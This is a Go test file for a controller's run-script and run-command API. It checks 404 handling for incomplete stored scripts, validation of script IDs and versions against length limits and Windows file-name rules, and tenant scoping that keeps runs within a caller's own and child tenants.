func TestPostRunScript_IncompleteRecordIs404(t *testing.T) {
	server, manager, queue := setupRunServer(t, pinStewards())
	store := pkgtesting.SetupTestStorage(t).GetConfigStore()
	library, err := scriptmodule.NewTenantScriptRepository(store)
	require.NoError(t, err)
	server.SetScriptRepository(library)

	strips := map[string]string{"no-metadata": "metadata", "no-version": "metadata.version"}
	for id, field := range strips {
		storeRunScript(t, server, pinTenant, id, "1.0.0", "echo incomplete\n")
		for _, scope := range []string{"latest", "1.0.0"} {
			damageStoredRunScript(t, store, pinTenant, id, scope, stripStoredRunScriptField(t, field))
		}
	}

	for id := range strips {
		t.Run("404 "+id+" named version", func(t *testing.T) {
			rec := postRunScript(t, server, pinCaller(), map[string]interface{}{
				"target": "id:steward-pin", "script_id": id, "script_version": "1.0.0",
			})
			require.Equal(t, http.StatusNotFound, rec.Code, rec.Body.String())
			assert.Equal(t, "SCRIPT_NOT_FOUND", codeOf(t, rec))
			var resp ErrorResponse
			require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
			require.NotNil(t, resp.Error)
			assert.Equal(t, "Script not found", resp.Error.Message)
			assertNoRunCreated(t, manager)
			assertQueueEmpty(t, queue, "steward-pin")
		})
		assertRunScriptWithoutVersionRefused(t, server, manager, queue, id)
	}
}

// merged returns the union of the given case tables.
func merged(tables ...map[string]map[string]interface{}) map[string]map[string]interface{} {
	out := map[string]map[string]interface{}{}
	for _, table := range tables {
		for name, body := range table {
			out[name] = body
		}
	}
	return out
}

// TestScriptRefNamesStoredObject_LengthAndInteriorDots: the pre-check accepts valid
// references (an interior "..", a 64 character id) and refuses what cannot fit one
// file name.
func TestScriptRefNamesStoredObject_LengthAndInteriorDots(t *testing.T) {
	long := func(n int) string { return strings.Repeat("a", n) }
	for name, c := range map[string]struct {
		id, version string
		want        bool
	}{
		"interior dots":               {"a..b", "", true},
		"64 char id":                  {long(64), "1.0.0", true},
		"dot dash underscore upper":   {"My-Script_v1.2", "v1.2.3", true},
		"prerelease and build":        {"deploy", "1.0.0-rc.1+build.5", true},
		"v prefix":                    {"deploy", "v1.2.3", true},
		"300 char id":                 {long(300), "", false},
		"300 char version":            {"deploy", long(300), false},
		"200 id and 60 version":       {long(200), long(60), false},
		"fits one component exactly":  {long(200), long(49), true},
		"one byte over the component": {long(200), long(50), false},
		"drive letter":                {"c:evil", "", false},
	} {
		assert.Equal(t, c.want, scriptRefNamesStoredObject(c.id) && scriptRefNamesStoredObject(c.version) && scriptRefFitsFileName(c.id, c.version), name)
	}
}

// TestScriptRefNamesStoredObject_WindowsFileNameRule: the pre-check refuses and
// accepts exactly the values TestValidateLeafField_WindowsFileNameRule
// (pkg/storage/providers/internal/keysafe) holds for the store's key rule, as an id
// and as a version.
func TestScriptRefNamesStoredObject_WindowsFileNameRule(t *testing.T) {
	for value, refused := range map[string]bool{
		"a:b": true, "a*b": true, "a?b": true, "a<b": true, "a>b": true, "a|b": true, `a"b`: true,
		"CON": true, "con": true, "con.txt": true, "COM1": true, "LPT9.log": true, "aux.tar.gz": true,
		"PRN": true, "nul": true, "Lpt1": true,
		"deploy": false, "CONSOLE": false, "COM10": false, "nul-check": false, "My-Script_v1.2": false,
		"deploy-con": false, "LPT0": false, "1.0.0": false,
	} {
		assert.Equal(t, !refused, scriptRefNamesStoredObject(value), value)
		assert.Equal(t, !refused, scriptRefCanExist(value, "1.0.0"), "id "+value)
		assert.Equal(t, !refused, scriptRefCanExist("deploy", value), "version "+value)
	}
}

// TestPostRunScript_ValidReferencesFoundWhenStored: the pre-check does not hide a
// script the store accepts, and an over-long reference is a 404, not a 500.
func TestPostRunScript_ValidReferencesFoundWhenStored(t *testing.T) {
	server, manager, queue := setupRunServer(t, pinStewards())
	ids := []string{"a..b", "My-Script_v1.2", "UPPER", strings.Repeat("a", 64)}
	for _, id := range ids {
		storeRunScript(t, server, pinTenant, id, "1.0.0", "echo "+id+"\n")
		for _, version := range []string{"1.0.0"} {
			body := map[string]interface{}{"target": "id:steward-pin", "script_id": id, "script_version": version}
			rec := postRunScript(t, server, pinCaller(), body)
			require.Equal(t, http.StatusOK, rec.Code, id+" "+version+" "+rec.Body.String())
		}
	}

	for name, body := range map[string]map[string]interface{}{
		"300 char id":       {"script_id": strings.Repeat("a", 300), "script_version": "1.0.0"},
		"300 char version":  {"script_id": "UPPER", "script_version": "1.0.0-" + strings.Repeat("a", 294)},
		"200 id and 60 ver": {"script_id": strings.Repeat("a", 200), "script_version": "1.0.0-" + strings.Repeat("a", 54)},
	} {
		body["target"] = "id:steward-pin"
		before, err := manager.ListRuns(context.Background(), "", 100, 0)
		require.NoError(t, err)
		rec := postRunScript(t, server, pinCaller(), body)
		assert.Equal(t, http.StatusNotFound, rec.Code, name+" "+rec.Body.String())
		assert.Equal(t, "SCRIPT_NOT_FOUND", codeOf(t, rec), name)
		after, err := manager.ListRuns(context.Background(), "", 100, 0)
		require.NoError(t, err)
		assert.Len(t, after, len(before), name)
	}
	_ = queue
}

// setupSubtreeRunServer is a run server over the real fleet.MemoryQuery (which
// applies the search filter, unlike staticRunFleetQuery) with stewards in msp-a,
// its child client-1 and the sibling msp-b of the seeded tenant tree.
func setupSubtreeRunServer(t *testing.T) (*Server, *controllerrun.Manager, *scriptmodule.ExecutionQueue) {
	t.Helper()
	server, manager, queue := setupRunServer(t, nil)
	seedTenantTree(t, server)
	server.fleetQuery = fleet.NewMemoryQuery(fixedStewardProvider{
		{ID: "s-msp-a", TenantID: "msp-a"},
		{ID: "s-client-1", TenantID: "client-1"},
		{ID: "s-msp-b", TenantID: "msp-b"},
	})
	return server, manager, queue
}

// runJobDevices posts a signed command and returns the device IDs of the run's jobs.
func runJobDevices(t *testing.T, server *Server, manager *controllerrun.Manager, caller *Principal, target string, signedTargets []string) []string {
	t.Helper()
	rec := postRunCommand(t, server, caller, signedCommandBody(t, server, caller.ID, target, signedTargets))
	require.Equal(t, http.StatusOK, rec.Code, rec.Body.String())
	var resp APIResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	runID := resp.Data.(map[string]interface{})["run_id"].(string)
	jobs, err := manager.ListRunJobs(context.Background(), runID)
	require.NoError(t, err)
	devices := make([]string, 0, len(jobs))
	for _, job := range jobs {
		devices = append(devices, job.DeviceID)
	}
	return devices
}

// TestPostRunCommand_ParentTenantTargetsChildTenantSteward: a tenant-scoped caller's
// run targets stewards in its descendant tenants, the same set fleet/resolve and
// operator-payload sign/begin resolve for it, and never a sibling tenant's.
func TestPostRunCommand_ParentTenantTargetsChildTenantSteward(t *testing.T) {
	server, manager, queue := setupSubtreeRunServer(t)
	caller := runPrincipal("msp-a-admin", []string{"steward:execute-scripts"}, "msp-a")

	devices := runJobDevices(t, server, manager, caller, "id:s-client-1", []string{"s-client-1"})
	assert.Equal(t, []string{"s-client-1"}, devices, "an id: target in a child tenant gets exactly one job")
	assert.Len(t, queue.PeekForDevice("s-client-1"), 1, "the child-tenant steward has one queued execution")
	assert.Equal(t, 1, queue.GetTotalQueueDepth(), "nothing else is queued")

	devices = runJobDevices(t, server, manager, caller, "all", []string{"s-msp-a", "s-client-1"})
	assert.ElementsMatch(t, []string{"s-msp-a", "s-client-1"}, devices,
		"target all covers the caller's tenant and its child tenant, not the sibling msp-b")
	assert.Len(t, queue.PeekForDevice("s-msp-a"), 1, "the caller's own steward is queued")
	assert.Empty(t, queue.PeekForDevice("s-msp-b"), "a sibling tenant's steward is never queued")
}

// storeAPIScopedRunScript stores script namedRunScript 1.0.0 in tenantID's library and,
// when scope is not empty, sets that permission list on the version.
func storeAPIScopedRunScript(t *testing.T, server *Server, tenantID string, scope []string) {
	t.Helper()
	vs := storeRunScript(t, server, tenantID, namedRunScript, "1.0.0", "echo check\n")
	if len(scope) == 0 {
		return
	}
	cs := pkgtesting.SetupTestStorage(t).GetConfigStore()
	server.SetPrivilegeStore(cs)
	setScriptPerms(t, cs, tenantID, vs, scope...)
}

// TestPostRunScript_TenantCallerTargetsChildTenantSteward: a library script run by a
// tenant-scoped caller reaches its tenant and its child tenant, never a sibling.
func TestPostRunScript_TenantCallerTargetsChildTenantSteward(t *testing.T) {
	server, manager, queue := setupSubtreeRunServer(t)
	caller := runPrincipal("msp-a-admin", []string{"steward:execute-scripts"}, "msp-a")
	storeAPIScopedRunScript(t, server, "msp-a", nil)

	runID := runIDOf(t, postRunScript(t, server, caller, runScriptBodyFor("all")))
	jobs, err := manager.ListRunJobs(context.Background(), runID)
	require.NoError(t, err)
	devices := make([]string, 0, len(jobs))
	for _, job := range jobs {
		devices = append(devices, job.DeviceID)
	}
	assert.ElementsMatch(t, []string{"s-msp-a", "s-client-1"}, devices)
	assert.Empty(t, queue.PeekForDevice("s-msp-b"), "a sibling tenant's steward is never queued")
}

// TestPostRunScript_APIScopedScriptOnChildTenantSteward_Refused: a script that needs
// API access gets its steward a relay grant on the run's tenant, so it may not reach
// a steward in a child tenant: the request is refused whole and nothing is created.
// Targeting only the run tenant's own steward still runs.
func TestPostRunScript_APIScopedScriptOnChildTenantSteward_Refused(t *testing.T) {
	server, manager, queue := setupSubtreeRunServer(t)
	caller := runPrincipal("msp-a-admin", []string{"steward:execute-scripts"}, "msp-a")
	storeAPIScopedRunScript(t, server, "msp-a", []string{"steward:read-scripts"})

	for _, target := range []string{"all", "id:s-client-1"} {
		rec := postRunScript(t, server, caller, runScriptBodyFor(target))
		require.Equal(t, http.StatusForbidden, rec.Code, "%s: %s", target, rec.Body.String())
		assert.Equal(t, "API_SCOPE_TENANT_MISMATCH", codeOf(t, rec), target)
		assertNoRunCreated(t, manager)
		assert.Zero(t, queue.GetTotalQueueDepth(), "%s: nothing is queued", target)
	}

	runID := runIDOf(t, postRunScript(t, server, caller, runScriptBodyFor("id:s-msp-a")))
	jobs, err := manager.ListRunJobs(context.Background(), runID)
	require.NoError(t, err)
	require.Len(t, jobs, 1)
	assert.Equal(t, "s-msp-a", jobs[0].DeviceID)
}

// TestPostRunScript_RootNamedTenantSearchStaysExact: a root-scoped caller that names a
// tenant with ?tenant= runs on that tenant's stewards only, not on the tenants beneath
// it, even with a crossing on the named tenant.
func TestPostRunScript_RootNamedTenantSearchStaysExact(t *testing.T) {
	server, manager, _ := setupSubtreeRunServer(t)
	wireCrossingStore(t, server)
	caller := rootScopedPrincipal("root-operator-run")
	grantRunCrossing(t, server, caller.ID, "msp-a")
	storeAPIScopedRunScript(t, server, "msp-a", nil)

	rec := postRunWithPrincipal(t, server.handlePostRunScript, "/api/v1/runs/script?tenant=msp-a", caller, runScriptBodyFor("all"))
	runID := runIDOf(t, rec)
	jobs, err := manager.ListRunJobs(context.Background(), runID)
	require.NoError(t, err)
	require.Len(t, jobs, 1)
	assert.Equal(t, "s-msp-a", jobs[0].DeviceID)
}

// TestPostRun_NoMatchingSteward_RefusedAndNothingCreated: a run whose selector
// matches no steward is refused with NO_TARGETS_MATCHED on both run routes, and no
// run, job or queue entry is created.
func TestPostRun_NoMatchingSteward_RefusedAndNothingCreated(t *testing.T) {
	server, manager, queue := setupSubtreeRunServer(t)
	caller := runPrincipal("msp-a-admin", []string{"steward:execute-scripts"}, "msp-a")

	for name, post := range map[string]func() *httptest.ResponseRecorder{
		"command": func() *httptest.ResponseRecorder {
			return postRunCommand(t, server, caller, signedCommandBody(t, server, caller.ID, "id:does-not-exist", []string{"does-not-exist"}))
		},
		"script": func() *httptest.ResponseRecorder {
			return postRunScript(t, server, caller, runScriptBody("id:does-not-exist"))
		},
	} {
		rec := post()
		require.Equal(t, http.StatusBadRequest, rec.Code, "%s: %s", name, rec.Body.String())
		assert.Equal(t, "NO_TARGETS_MATCHED", codeOf(t, rec), name)
		assertNoRunCreated(t, manager)
		assert.Zero(t, queue.GetTotalQueueDepth(), "%s: nothing is queued", name)
	}
}
